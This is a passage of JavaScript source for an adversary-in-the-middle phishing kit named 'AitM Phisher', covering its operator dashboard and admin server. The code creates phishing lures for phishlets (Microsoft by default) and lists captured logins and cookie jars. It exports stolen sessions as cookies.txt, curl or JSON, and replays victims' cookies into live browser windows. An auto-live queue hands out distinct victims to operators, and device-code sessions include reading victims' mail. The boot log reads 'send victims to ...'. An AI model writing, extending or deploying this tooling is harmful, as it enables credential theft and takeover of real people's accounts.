          return '<tr><td class="mono">' + escx(String(s.id).slice(0, 10)) + '</td><td>' + escx(s.provider) + '</td><td>' + escx(s.status) + '</td><td>' + escx(s.upn || '—') + '</td><td class="mono">' + escx(s.userCode || '—') + '</td><td class="dim mono">' + (s.remainingMs ? Math.round(s.remainingMs / 1000) + 's' : '—') + '</td><td>' + (s.hasRefreshToken ? '<span class="badge ok">rt</span>' : '—') + '</td>' +
            '<td><button class="btn ghost sm" data-dcmail="' + escx(s.id) + '">mail</button> <a class="btn ghost sm" href="/api/dc/export?sid=' + escx(s.id) + '&format=json">export</a></td></tr>';
        }).join('') : '<tr><td class="empty" colspan="8">no device-code sessions</td></tr>') +
      '</tbody></table></div></section>';
  }

  function viewLogs() {
    return '<section class="panel"><div class="ph"><h2>Request log</h2><span class="pill">' + S.logs.length + '</span><div class="spacer" style="flex:1"></div>' +
      '<label class="chk"><input type="checkbox" id="logFollow" checked> follow</label></div><div class="pb scroll"><table><thead><tr><th>time</th><th>method</th><th>status</th><th>host</th><th>url</th><th>note</th></tr></thead><tbody>' +
      (S.logs.length ? S.logs.map(function (r) {
        var cls = r.status >= 500 ? 'bad' : r.status >= 400 ? 'warn' : '';
        return '<tr><td class="mono dim">' + clock(r.at).slice(11) + '</td><td class="mono">' + escx(r.method) + '</td><td><span class="badge ' + cls + '">' + escx(r.status) + '</span></td><td>' + escx(r.host) + '</td><td class="mono dim">' + escx(String(r.url || '').slice(0, 70)) + '</td><td class="dim">' + escx(r.note || '') + '</td></tr>';
      }).join('') : '<tr><td class="empty" colspan="6">no requests logged</td></tr>') +
      '</tbody></table></div></section>';
  }

  function viewSystem() {
    var st = S.status || {};
    return '' +
      '<div class="split">' +
        '<section class="panel"><div class="ph"><h2>Engine</h2></div><div class="pb" style="padding:14px 16px"><div class="kv">' +
          '<span class="k">listening</span><span>' + (st.started ? 'https :' + st.httpsPort + ' / http :' + st.httpPort : 'stopped') + '</span>' +
          '<span class="k">live port</span><span>' + escx(String(st.livePort || '—')) + '</span>' +
          '<span class="k">aad discovery</span><span>' + escx(String(st.aadDiscoveryPort || '—')) + '</span>' +
          '<span class="k">store</span><span>' + escx(st.dbKind || '—') + (st.storeFallback ? ' (fallback: ' + escx(st.storeFallback) + ')' : '') + '</span>' +
          '<span class="k">schema</span><span>' + escx(String(st.schemaVersion == null ? '—' : st.schemaVersion)) + '</span>' +
          '<span class="k">uptime</span><span>' + uptime() + '</span>' +
          '<span class="k">phishlets</span><span>' + escx((st.phishlets || []).join(', ') || '—') + '</span>' +
          '<span class="k">ca fp</span><span class="mono">' + escx(String(st.caFingerprint || '—').slice(0, 40)) + '</span>' +
        '</div><div style="margin-top:12px"><button class="btn ghost sm" id="copyCa">copy CA .pem</button></div></div></section>' +
        '<section class="panel"><div class="ph"><h2>Certificates</h2></div><div class="pb"><table><thead><tr><th>domain</th><th>expires</th><th>days</th></tr></thead><tbody>' +
          (S.certs.length ? S.certs.map(function (c) { return '<tr><td class="mono">' + escx(c.domain) + '</td><td class="mono dim">' + escx(String(c.notAfter || '').slice(0, 10)) + '</td><td class="' + (c.daysLeft <= 30 ? 'dim' : '') + '">' + (c.daysLeft <= 30 ? '<span class="badge warn">' + c.daysLeft + 'd</span>' : c.daysLeft + 'd') + '</td></tr>'; }).join('') : '<tr><td class="empty" colspan="3">no certs</td></tr>') +
        '</tbody></table></div></section>' +
      '</div>' +
      '<section class="panel"><div class="ph"><h2>Dashboard credentials</h2><span class="pill" id="auSrc">' + escx(BOOT.adminSource || '') + '</span></div><div class="pb" style="padding:14px 16px">' +
        '<div class="tools">' +
          '<div class="field"><label>username</label><input id="auUser" value="' + escx(BOOT.adminUser || 'admin') + '"></div>' +
          '<div class="field"><label>new password (required)</label><input id="auPass" type="text" placeholder="type a new password"></div>' +
          '<button class="btn" id="auSave">save credentials</button>' +
        '</div>' +
        '<div class="dim" style="margin-top:10px;font-size:12px">Saved to <code>data/admin.json</code> — overrides <code>.env</code>/<code>setup.json</code> and applies immediately (no restart). This tab remembers it; other tabs may be asked to log in again.</div>' +
      '</div></section>' +
      '<section class="panel"><div class="ph"><h2>Setup</h2></div><div class="pb" style="padding:14px 16px"><div class="kv">' +
        '<span class="k">base domain</span><span class="mono">' + escx(BOOT.baseDomain) + '</span>' +
        '<span class="k">admin user</span><span>' + escx(BOOT.adminUser) + '</span>' +
        '<span class="k">cert mode</span><span>' + escx(BOOT.setup.certMode || '—') + '</span>' +
        '<span class="k">acme challenge</span><span>' + escx(BOOT.setup.acmeChallenge || '—') + '</span>' +
        '<span class="k">cf zone</span><span>' + escx(BOOT.setup.cfZone || '—') + '</span>' +
        '<span class="k">cover page</span><span>' + (BOOT.setup.cover ? 'enabled' : 'disabled') + '</span>' +
        '<span class="k">domain expiry</span><span>' + (BOOT.domainExpiry ? escx(BOOT.domainExpiry) + ' (' + BOOT.domainExpiryDays + 'd)' : '—') + '</span>' +
      '</div></div></section>';
  }

  function render() {
    S.view = (location.hash || '#/overview').slice(2) || 'overview';
    if (!TITLES[S.view]) S.view = 'overview';
    renderNav(); setPills();
    $('#viewTitle').textContent = TITLES[S.view];
    var v = S.view;
    $('#view').innerHTML = v === 'overview' ? viewOverview() : v === 'sessions' ? viewSessions() : v === 'lures' ? viewLures()
      : v === 'live' ? viewLive() : v === 'devicecode' ? viewDevicecode() : v === 'logs' ? viewLogs() : viewSystem();
    if (v === 'live') { $('#autoChk').checked = S.autoplay; renderClaims(); }
    // Views whose data is only fetched on demand: pull it, then repaint so the
    // tab is never shown stale on first open.
    if (v === 'logs') refreshLogs().then(function () { if (S.view === 'logs') $('#view').innerHTML = viewLogs(); });
    if (v === 'devicecode') refreshDc().then(function () { if (S.view === 'devicecode') $('#view').innerHTML = viewDevicecode(); });
  }

  // ------------------------------------------------------------ drawer
  function closeDrawer() { $('#drawer').classList.remove('open'); }
  async function openSession(id) {
    $('#drawer').classList.add('open');
    $('#drawerTitle').textContent = 'Session ' + String(id).slice(0, 8);
    $('#drawerBody').innerHTML = '<div class="dim">loading…</div>';
    $('#drawerFoot').innerHTML = '';
    try {
      var d = await api('/api/session/' + encodeURIComponent(id));
      var creds = Object.entries(d.credentials || {});
      var jar = d.latestCookies;
      var cookies = (jar && jar.cookies) || [];
      var warn = (d.warnings || []).map(function (w) { return '<div class="warnline">⚠ ' + escx(w.title || w.code || w) + (w.detail ? ' — ' + escx(w.detail) : '') + '</div>'; }).join('');
      var artefacts = (d.sessionArtefacts || []);
      $('#drawerBody').innerHTML =
        '<h4 style="margin:0 0 8px;font-size:12px;color:var(--dim)">LOGINS</h4>' +
        (creds.length ? '<div class="kv">' + creds.map(function (kv) {
          var secret = /pass|secret|token/i.test(kv[0]);
          return '<span class="k">' + escx(kv[0]) + '</span><span><span data-secret>' + (secret ? '••••••' : escx(kv[1])) + '</span>' + (secret ? ' <button class="btn ghost sm" data-reveal="' + escx(kv[1]) + '">show</button>' : ' <button class="btn ghost sm" data-copy="' + escx(kv[1]) + '">copy</button>') + '</span>';
        }).join('') + '</div>' : '<div class="dim">no creds captured</div>') +
        '<h4 style="margin:18px 0 8px;font-size:12px;color:var(--dim)">SESSION ARTEFACTS</h4>' +
        (artefacts.length ? artefacts.map(function (a) { return '<span class="badge ok">' + escx(a.name) + '</span>'; }).join('') : '<span class="dim">none</span>') +
        '<h4 style="margin:18px 0 8px;font-size:12px;color:var(--dim)">COOKIE JAR (' + cookies.length + ')</h4>' +
        (cookies.length ? cookies.map(function (c) {
          var flags = [c.httpOnly && 'HttpOnly', c.secure && 'Secure', c.sameSite && 'SameSite=' + c.sameSite].filter(Boolean).map(function (f) { return '<span class="badge">' + escx(f) + '</span>'; }).join('');
          return '<div class="cookie"><b>' + escx(c.name) + '</b> = ' + escx(c.value) + '<br>' + flags + ' <span class="badge">' + escx(c.domain || '(host)') + '</span></div>';
        }).join('') : '<div class="dim">no cookie snapshot</div>') +
        warn +
        '<h4 style="margin:18px 0 8px;font-size:12px;color:var(--dim)">DETAIL</h4><div class="kv">' +
          '<span class="k">id</span><span>' + escx(d.id) + '</span>' +
          '<span class="k">phishlet</span><span>' + escx(d.phishlet) + '</span>' +
          '<span class="k">host</span><span>' + escx(d.host || '—') + '</span>' +
          '<span class="k">ip</span><span>' + escx(d.ip || '—') + '</span>' +
          '<span class="k">first seen</span><span>' + clock(d.first_seen) + '</span>' +
          '<span class="k">last seen</span><span>' + clock(d.last_seen) + '</span>' +
          '<span class="k">user agent</span><span>' + escx(d.user_agent || '—') + '</span>' +
        '</div>';
      $('#drawerFoot').innerHTML =
        '<button class="btn" data-live="' + escx(id) + '">Open live session</button>' +
        '<a class="btn ghost" href="/api/export/' + escx(id) + '?format=cookies.txt">cookies.txt</a>' +
        '<a class="btn ghost" href="/api/export/' + escx(id) + '?format=curl">curl</a>' +
        '<a class="btn ghost" href="/api/export/' + escx(id) + '?format=json">json</a>';
    } catch (e) { $('#drawerBody').innerHTML = '<div class="bad">failed: ' + escx(e.message) + '</div>'; }
  }

  // ------------------------------------------------------------ modals
  function modal(html) { $('#modalBox').innerHTML = html; $('#modal').classList.add('open'); }
  function closeModal() { $('#modal').classList.remove('open'); }
  function mintModal() {
    var opts = (S.phishlets.loaded || []).map(function (p) { return '<option value="' + escx(p.name) + '"' + (p.name === 'microsoft' ? ' selected' : '') + '>' + escx(p.name) + '</option>'; }).join('');
    modal('<h3>New lure</h3>' +
      '<div class="field" style="margin-bottom:10px"><label>phishlet</label><select id="mLph">' + opts + '</select></div>' +
      '<div class="field" style="margin-bottom:10px"><label>label</label><input id="mLlabel" value="admin"></div>' +
      '<div class="field"><label>landing path</label><input id="mLpath" value="/"></div>' +
      '<div class="row"><button class="btn ghost" data-close>cancel</button><button class="btn" id="mCreate">create</button></div>');
    $('#mCreate').addEventListener('click', async function () {
      try {
        var l = await api('/api/lure/new', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ phishlet: $('#mLph').value, label: $('#mLlabel').value, path: $('#mLpath').value }) });
        closeModal(); toast('lure created'); copy(l.url, 'lure URL'); refreshLures(); render();
      } catch (e) { toast('lure failed: ' + e.message, 'bad'); }
    });
  }
  function confirmModal(msg, fn) {
    modal('<h3>Confirm</h3><div class="dim">' + escx(msg) + '</div><div class="row"><button class="btn ghost" data-close>cancel</button><button class="btn danger" id="mYes">revoke</button></div>');
    $('#mYes').addEventListener('click', function () { closeModal(); fn(); });
  }

  // ------------------------------------------------------------ live
  async function openLive(id) {
    try {
      var r = await api('/api/live/' + encodeURIComponent(id), { method: 'POST' });
      toast('opening live — ' + (r.cookieCount || 0) + ' cookies planted, expiring in ' + Math.round((r.expiresInMs || 0) / 1000) + 's');
      window.open(r.url, '_blank');
    } catch (e) { toast('open live failed: ' + e.message, 'bad'); }
  }
  async function pollAutoplay() {
    if (!S.autoplay || S.paused) return;
    try {
      var fresh = await api('/autoplay.json?viewer=' + encodeURIComponent(S.viewer) + '&ready=1&quiet=' + ($('#quietIn') ? $('#quietIn').value : 15));
      fresh.forEach(function (s) {
        toast('READY ' + (s.host || String(s.id).slice(0, 8)) + ' — opening live [' + S.viewer + ']');
        window.open('/api/live/' + encodeURIComponent(s.id) + '?redirect=1', '_blank');
      });
    } catch (e) { /* transient */ }
  }

  // ------------------------------------------------------------ data + poll
  async function refreshSessions() { try { S.sessions = await api('/api/sessions.json'); } catch (e) { /* */ } }
  async function refreshStatus() { try { S.status = (await api('/api/status.json')).status; } catch (e) { /* */ } }
  async function refreshLures() { try { S.lures = await api('/api/lures.json'); } catch (e) { /* */ } }
  async function refreshLogs() { try { S.logs = await api('/api/logs.json?limit=200'); } catch (e) { /* */ } }
  async function refreshCerts() { try { S.certs = await api('/api/certs.json'); } catch (e) { /* */ } }
  async function refreshPhishlets() { try { S.phishlets = await api('/api/phishlets.json'); } catch (e) { /* */ } }
  async function refreshDc() { try { S.dc = await api('/api/dc.json'); } catch (e) { /* */ } }
  async function refreshClaims() { try { S.claims = await api('/api/claims.json'); } catch (e) { /* */ } }

  async function bootstrapData() {
    await Promise.all([refreshSessions(), refreshStatus(), refreshLures(), refreshPhishlets(), refreshCerts(), refreshDc(), refreshLogs(), refreshClaims()]);
    render();
  }

  async function tick() {
    if (S.paused) return;
    await refreshSessions();
    await refreshStatus();
    if (S.view === 'sessions' || S.view === 'overview') render();
    else { renderNav(); setPills(); }
    if (S.view === 'logs') { await refreshLogs(); render(); }
    if (S.view === 'live') { await refreshClaims(); renderClaims(); }
    if (S.view === 'devicecode') { await refreshDc(); }
  }

  // ------------------------------------------------------------ events
  document.addEventListener('click', function (ev) {
    var t = ev.target;
    if (t.matches && t.matches('[data-close]')) return closeModal();
    if (t.id === 'drawerClose') return closeDrawer();
    if (t.id === 'modal') return closeModal();
    var go = t.closest && t.closest('[data-go]'); if (go) { location.hash = '#/' + go.dataset.go; return; }
    var live = t.closest && t.closest('[data-live]'); if (live) { ev.preventDefault(); return openLive(live.dataset.live); }
    var cp = t.closest && t.closest('[data-copy]'); if (cp) { ev.preventDefault(); return copy(cp.dataset.copy, 'copied'); }
    var rv = t.closest && t.closest('[data-reveal]'); if (rv) { var sp = rv.parentElement.querySelector('[data-secret]'); if (rv.dataset.shown === '1') { sp.textContent = '\u2022\u2022\u2022\u2022\u2022\u2022'; rv.dataset.shown = ''; rv.textContent = 'show'; } else { sp.textContent = rv.dataset.reveal; rv.dataset.shown = '1'; rv.textContent = 'hide'; } return; }
    var rev = t.closest && t.closest('[data-revoke]'); if (rev) { ev.preventDefault(); return confirmModal('Revoke this lure? New victims using it will get the decoy.', async function () { try { await api('/api/lure/revoke', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ token: rev.dataset.revoke }) }); toast('lure revoked'); await refreshLures(); render(); } catch (e) { toast('revoke failed', 'bad'); } }); }
    var dcm = t.closest && t.closest('[data-dcmail]'); if (dcm) { ev.preventDefault(); return dcMail(dcm.dataset.dcmail); }
    var row = t.closest && t.closest('tr[data-sid]'); if (row && !t.closest('button') && !t.closest('a')) return openSession(row.dataset.sid);
    if (t.id === 'mintBtn') return mintModal();
    if (t.id === 'resetClaims') { api('/claims/reset', { method: 'POST' }).then(function () { toast('queue reset'); refreshClaims().then(renderClaims); }); return; }
    if (t.id === 'copyCa') { api('/api/ca.pem').then(function (p) { copy(p, 'CA pem'); }); return; }
    if (t.id === 'auSave') {
      var u = ($('#auUser').value || '').trim() || 'admin';
      var p = $('#auPass').value || '';
      if (!p) { toast('enter a password to save', 'warn'); return; }
      api('/api/admin/creds', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ user: u, pass: p }) })
        .then(function () { try { localStorage.setItem('aitm_auth', b64(u + ':' + p)); } catch (e) {} var s = $('#auSrc'); if (s) s.textContent = 'admin.json'; var pw = $('#auPass'); if (pw) pw.value = ''; toast('dashboard credentials updated'); })
        .catch(function (e) { toast('save failed: ' + e.message, 'bad'); });
      return;
    }
    if (t.id === 'refreshBtn') { bootstrapData(); toast('refreshed'); return; }
    if (t.id === 'dcBegin') { api('/api/dc/begin', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ provider: $('#dcProv').value }) }).then(function () { toast('flow started'); refreshDc().then(render); }).catch(function (e) { toast(e.message, 'bad'); }); return; }
  });
  async function dcMail(sid) {
    try { var r = await api('/api/dc/mail?sid=' + encodeURIComponent(sid)); var items = r.items || r; modal('<h3>Recent mail</h3><div class="scroll" style="max-height:50vh">' + ((items && items.length) ? items.map(function (m) { return '<div class="cookie"><b>' + escx(m.subject || '(no subject)') + '</b><br><span class="dim">' + escx(m.from || '') + ' · ' + escx(String(m.date || '').slice(0, 19)) + '</span></div>'; }).join('') : '<div class="dim">no messages</div>') + '</div><div class="row"><button class="btn ghost" data-close>close</button></div>'); } catch (e) { toast('mail failed: ' + e.message, 'bad'); }
  }
  document.addEventListener('change', function (ev) {
    var t = ev.target;
    if (t.id === 'pauseChk') { S.paused = t.checked; toast(S.paused ? 'auto-refresh paused' : 'auto-refresh on'); }
    if (t.id === 'autoChk') { S.autoplay = t.checked; localStorage.setItem('autoplay', S.autoplay ? '1' : '0'); toast(S.autoplay ? 'AUTO-LIVE armed' : 'AUTO-LIVE off'); render(); }
    if (t.id === 'viewerIn') { S.viewer = t.value.trim() || S.viewer; localStorage.setItem('aitm_viewer', S.viewer); }
    if (t.id === 'fPhish') { S.f.phishlet = t.value; render(); }
    if (t.id === 'fReady') { S.f.ready = t.checked; render(); }
    if (t.id === 'fCreds') { S.f.creds = t.checked; render(); }
    if (t.id === 'fSort') { S.f.sort = t.value; render(); }
  });
  document.addEventListener('input', function (ev) {
    if (ev.target.id === 'globalSearch') { S.f.q = ev.target.value; if (S.view !== 'sessions') location.hash = '#/sessions'; else render(); }
  });
  window.addEventListener('hashchange', render);
  document.addEventListener('keydown', function (ev) { if (ev.key === 'Escape') { closeDrawer(); closeModal(); } });

  // ------------------------------------------------------------ go
  renderNav();
  bootstrapData();
  setInterval(tick, 4000);
  setInterval(pollAutoplay, 4000);
})();
</script>
</body></html>`;
}

// ---------------------------------------------------------------- admin server

const admin = http.createServer(async (req, res) => {
  const u = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
  const send = (code, type, body) => { res.writeHead(code, { 'content-type': type, 'cache-control': 'no-store' }); res.end(body); };
  const json = (obj, code = 200) => send(code, 'application/json; charset=utf-8', JSON.stringify(obj, null, 2));
  const redirect = (loc) => { res.writeHead(302, { location: loc, 'cache-control': 'no-store' }); res.end(); };
  const bodyJson = () => new Promise((resolve) => {
    const c = []; req.on('data', (d) => c.push(d));
    req.on('end', () => { try { resolve(JSON.parse(Buffer.concat(c).toString() || '{}')); } catch (e) { resolve({}); } });
  });

  // Basic auth on the dashboard (reachable at admin.<domain> as well as via a
  // tunnel). /healthz stays open for probes.
  if (ADMIN_PASS && u.pathname !== '/healthz') {
    const hdr = req.headers.authorization || '';
    const expect = 'Basic ' + Buffer.from(`${ADMIN_USER}:${ADMIN_PASS}`).toString('base64');
    if (hdr !== expect) {
      res.writeHead(401, { 'www-authenticate': 'Basic realm="AitM Phisher", charset="UTF-8"', 'content-type': 'text/plain' });
      return res.end('auth required');
    }
  }

  // AUTO-LIVE queue: viewers (browser windows / Firefox containers) poll here.
  // A session is CLAIMED for the first viewer that sees it, so N concurrent
  // viewers each receive distinct victims. READY + quiet + fresh only.
  if (u.pathname === '/autoplay.json') {
    const viewer = String(u.searchParams.get('viewer') || 'op1').slice(0, 40);
    const freshMin = Math.min(Math.max(Number(u.searchParams.get('fresh')) || 15, 1), 720);
    const quietMs = Math.min(Math.max(Number(u.searchParams.get('quiet')) || 15, 0), 600) * 1000;
    const wantReady = u.searchParams.get('ready') !== '0';
    const cutoff = Date.now() - freshMin * 60000;
    const all = engine.listSessions(200, 0).sort((a, b) => (b.last_seen || 0) - (a.last_seen || 0));
    const out = [];
    for (const s of all) {
      if (claims.has(s.id)) continue;
      if (wantReady && !sessionReady(s.id)) continue;
      const stamp = Number(s.last_seen || s.first_seen || 0);
      if (stamp < cutoff) continue;
      if (Date.now() - stamp < quietMs) continue;
      claims.set(s.id, { viewer, at: Date.now() });
      out.push({ id: s.id, host: s.host || '', phishlet: s.phishlet, when: stamp, ready: true });
      break;
    }
    return json(out);
  }
  if (u.pathname === '/claims/reset') {
    const n = claims.size;
    claims.clear();
    console.log(`${ts()} [admin] autoplay claims cleared (${n})`);
    return json({ cleared: n });
  }
  if (u.pathname === '/api/claims.json') {
    const now = Date.now();
    for (const [id, c] of [...claims]) if (now - c.at > 10 * 60000) claims.delete(id);
    const ids = new Set([...claims.keys()]);
    const hosts = new Map(engine.listSessions(500, 0).map((s) => [s.id, s.host || '']));
    return json([...claims].map(([id, c]) => ({ id, viewer: c.viewer, at: c.at, host: hosts.get(id) || '' })));
  }

  if (u.pathname === '/healthz') return send(200, 'text/plain', 'ok');

  // ------------------------------------------------------------- JSON API
  if (u.pathname === '/api/status.json') {
    return json({ status: engine.status(), domainExpiry: setup.domainExpiry || null, startedAt: STARTED_AT });
  }
  if (u.pathname === '/api/admin.json') {
    return json({ user: ADMIN_USER, hasPass: !!ADMIN_PASS, source: ADMIN_PASS_SRC });
  }
  if (u.pathname === '/api/admin/creds') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    const user = String(b.user || ADMIN_USER).trim() || 'admin';
    const pass = b.pass != null && b.pass !== '' ? String(b.pass) : ADMIN_PASS;
    try { saveAdminCreds(user, pass); } catch (e) { return json({ error: e.message }, 500); }
    console.log(`${ts()} [admin] dashboard credentials updated (user ${user})`);
    return json({ ok: true, user, source: 'admin.json' });
  }
  if (u.pathname === '/api/sessions.json') {
    return json(withReady(engine.listSessions(500, 0)).map(sessionView));
  }
  if (u.pathname.startsWith('/api/session/')) {
    const id = decodeURIComponent(u.pathname.slice('/api/session/'.length));
    const d = engine.sessionDetail(id);
    if (!d) return json({ error: 'unknown session' }, 404);
    return json({ ...d, ready: sessionReady(id) });
  }
  if (u.pathname === '/api/lures.json') return json(engine.listLures());
  if (u.pathname === '/api/phishlets.json') return json(engine.listPhishlets());
  if (u.pathname === '/api/certs.json') return json(engine.certReport());
  if (u.pathname === '/api/ca.pem') return send(200, 'application/x-pem-file', engine.caPem() || '');
  if (u.pathname === '/api/logs.json') return json(engine.requestLog(Math.min(Number(u.searchParams.get('limit')) || 200, 1000)));
  if (u.pathname === '/api/dc.json') return json(engine.dcDescribe());
  if (u.pathname === '/api/dc/begin' || u.pathname === '/api/dc/begin.json') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try { return json(engine.dcBegin(b.provider, b)); } catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/dc/mail') {
    try { return json(engine.dcListMail(u.searchParams.get('sid'), 25)); } catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/dc/export') {
    try {
      const e = engine.dcExport(u.searchParams.get('sid'), u.searchParams.get('format') || 'json');
      res.writeHead(200, { 'content-type': 'application/octet-stream', 'content-disposition': `attachment; filename="${e.filename}"`, 'cache-control': 'no-store' });
      return res.end(e.content);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/export/')) {
    const id = decodeURIComponent(u.pathname.slice('/api/export/'.length));
    const format = u.searchParams.get('format') || 'cookies.txt';
    try {
      const e = engine.exportSession(id, format);
      const type = format === 'json' ? 'application/json' : 'text/plain; charset=utf-8';
      res.writeHead(200, { 'content-type': type, 'content-disposition': `attachment; filename="${e.filename}"`, 'cache-control': 'no-store' });
      return res.end(e.content);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/lure/new')) {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try {
      const names = engine.listPhishlets().loaded.map((p) => p.name);
      const phishlet = b.phishlet || (names.includes('microsoft') ? 'microsoft' : names[0]);
      const lure = engine.createLure({ phishlet, path: b.path || '/', label: b.label || 'admin' });
      console.log(`${ts()} [admin] lure created for ${phishlet}: ${lure.url}`);
      return json(lure);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname === '/api/lure/revoke') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    const t = b.token;
    if (!t) return json({ error: 'token required' }, 400);
    return json({ revoked: engine.revokeLure(t) });
  }
  // Open live. ?redirect=1 302s (auto-live popups); otherwise JSON for the SPA.
  if (u.pathname.startsWith('/api/live/')) {
    const id = decodeURIComponent(u.pathname.slice('/api/live/'.length));
    try {
      const r = await engine.openLiveSession(id);
      console.log(`${ts()} [admin] open live ${id} -> ${r.url}`);
      if (u.searchParams.get('redirect') === '1') return redirect(r.url);
      return json(r);
    } catch (err) { return json({ error: err.message }, 400); }
  }

  // ------------------------------------------------------------- legacy paths
  if (u.pathname === '/sessions.json') return json(withReady(engine.listSessions(200, 0)));
  if (u.pathname.startsWith('/session/')) {
    const id = decodeURIComponent(u.pathname.slice('/session/'.length)).replace(/\.json$/, '');
    const d = engine.sessionDetail(id);
    if (!d) return send(404, 'text/plain', `unknown session ${id}`);
    return json(d);
  }
  if (u.pathname === '/lures.json') return json(engine.listLures());
  if (u.pathname === '/lure/new') {
    try {
      const names = engine.listPhishlets().loaded.map((p) => p.name);
      const phishlet = u.searchParams.get('phishlet') || (names.includes('microsoft') ? 'microsoft' : names[0]);
      return json(engine.createLure({ phishlet, path: '/', label: u.searchParams.get('label') || 'admin' }));
    } catch (err) { return send(400, 'text/plain', `lure failed: ${err.message}`); }
  }
  if (u.pathname === '/lure/revoke') {
    const t = u.searchParams.get('token');
    if (!t) return send(400, 'text/plain', 'token required');
    return json({ revoked: engine.revokeLure(t) });
  }
  if (u.pathname.startsWith('/live/')) {
    const id = decodeURIComponent(u.pathname.slice('/live/'.length));
    try { const r = await engine.openLiveSession(id); return redirect(r.url); }
    catch (err) { return send(400, 'text/plain', `could not open session ${id}: ${err.message}`); }
  }

  if (u.pathname === '/' || u.pathname === '') return send(200, 'text/html; charset=utf-8', page());
  res.writeHead(302, { location: '/' }); res.end();
});

// -------------------------------------------------------------------- boot

// Daily cert check: reissue when <30 days remain, using the DNS-01 hook. The
// CA refuses to renew earlier than ~30 days out, so this is safe to poll.
// Also warns when the REGISTRAR expiry is near (the classic silent domain loss).
function daysUntil(dateStr) {
  if (!dateStr) return null;
  const t = new Date(dateStr).getTime();
  if (!t) return null;
  return Math.round((t - Date.now()) / 86400000);
}

function startCertRenewal() {
  const cfOk = !!(setup.cfToken);
  const check = async () => {
    try {
      const dd = daysUntil(setup.domainExpiry);
      if (dd !== null && dd <= 30) {
        console.log(`${ts()} [domain] ${setup.baseDomain} expires in ${dd} days — renew at the registrar (auto-renew ON)`);
      }
      const report = engine.certReport();
      const leaf = report.find((c) => c.domain === setup.baseDomain);
      if (!leaf) return;
      if (leaf.daysLeft > 30) return;
      if (!cfOk) return console.log(`${ts()} [cert] ${leaf.domain} expires in ${leaf.daysLeft}d but no cfToken — cannot auto-renew`);
      console.log(`${ts()} [cert] renewing ${leaf.domain} (${leaf.daysLeft}d left)`);
      await engine.issueCert({ domain: setup.baseDomain, challenge: 'dns-01', staging: false });
      console.log(`${ts()} [cert] renewed`);
    } catch (err) {
      console.log(`${ts()} [cert] renewal failed: ${err.message}`);
    }
  };
  check();
  setInterval(check, 12 * 3600 * 1000); // twice a day
}

(async () => {
  console.log(`AitM Phisher (headless)  home=${dataRoot()}  domain=${setup.baseDomain}`);
  await engine.start();
  startCertRenewal();
  console.log(`${ts()} [boot] proxy listening :${engine.httpsPort} (https) and :${engine.httpPort} (http)`);
  console.log(`${ts()} [boot] dashboard auth: user "${ADMIN_USER}" (password from ${ADMIN_PASS_SRC})`);
  admin.listen(ADMIN_PORT, ADMIN_BIND, () => {
    console.log(`${ts()} [boot] admin on http://${ADMIN_BIND}:${ADMIN_PORT}  (ssh -L ${ADMIN_PORT}:127.0.0.1:${ADMIN_PORT} user@host)`);
    console.log(`${ts()} [boot] live-session injector port = ${setup.livePort || 'ephemeral'} (firewall it for remote opens)`);
  });
  console.log(`${ts()} [boot] ready - send victims to https://${setup.baseDomain}/?l=...`);
})().catch((err) => {
  console.error(`${ts()} [FATAL] ${err.stack || err.message}`);
  process.exit(1);
});

let closing = false;
async function shutdown(signal) {
  if (closing) return;
  closing = true;
  console.log(`${ts()} [shutdown] ${signal}`);
  try { admin.close(); } catch (e) { /* */ }
  try { await engine.stop(); } catch (e) { /* */ }
  process.exit(0);
}
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('SIGTERM', () => shutdown('SIGTERM'));

// A malformed request on the admin port shouldn't kill the proxy.
admin.on('clientError', (err, sock) => { try { sock.destroy(); } catch (e) { /* */ } });
admin.on('error', (err) => console.error(`${ts()} [admin] ${err.message}`));
